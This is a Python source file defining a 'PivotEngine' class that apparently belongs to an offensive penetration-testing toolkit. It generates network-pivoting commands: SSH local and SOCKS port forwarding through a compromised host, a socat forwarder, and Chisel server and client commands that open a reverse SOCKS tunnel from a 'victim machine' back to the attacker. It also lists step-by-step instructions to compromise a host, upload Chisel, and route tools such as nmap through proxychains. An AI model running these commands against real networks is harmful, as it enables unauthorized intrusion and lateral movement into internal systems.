from utils.logger import log_info, log_error, log_warning

class PivotEngine:
    def __init__(self, pivot_host):
        self.pivot_host = pivot_host

    def generate_ssh_tunnel_cmd(self, internal_ip, internal_port, lport):
        # Local Port Forwarding: Access internal service via pivot
        return f"ssh -L {lport}:{internal_ip}:{internal_port} user@{self.pivot_host}"

    def generate_dynamic_ssh_cmd(self, lport=1080):
        # Dynamic Port Forwarding (SOCKS Proxy)
        return f"ssh -D {lport} -N user@{self.pivot_host}"

    def generate_socat_cmd(self, lport, target_ip, target_port):
        # Socat forwarder on pivot host
        return f"socat TCP-LISTEN:{lport},fork TCP:{target_ip}:{target_port} &"

    def generate_chisel_server_cmd(self, lport=8000):
        # Run on attacker machine
        return f"./chisel server -p {lport} --reverse"

    def generate_chisel_client_cmd(self, server_ip, server_port):
        # Run on victim machine
        return f"./chisel client {server_ip}:{server_port} R:socks"

    def get_pivot_instructions(self, method="ssh"):
        if method == "ssh":
            return [
                "1. Compromise a host with SSH access.",
                "2. Run 'ssh -D 1080 user@compromised-host' to create a SOCKS proxy.",
                "3. Configure ProxyChains to use 127.0.0.1:1080.",
                "4. Run tools via proxychains (e.g., 'proxychains nmap ...')."
            ]
        elif method == "chisel":
             return [
                "1. Run Chisel server on your machine: './chisel server -p 8000 --reverse'",
                "2. Upload Chisel binary to compromised host.",
                "3. Run client on compromised host: './chisel client <YOUR_IP>:8000 R:socks'",
                "4. Use SOCKS proxy on port 1080 (default) via ProxyChains."
             ]
        return []
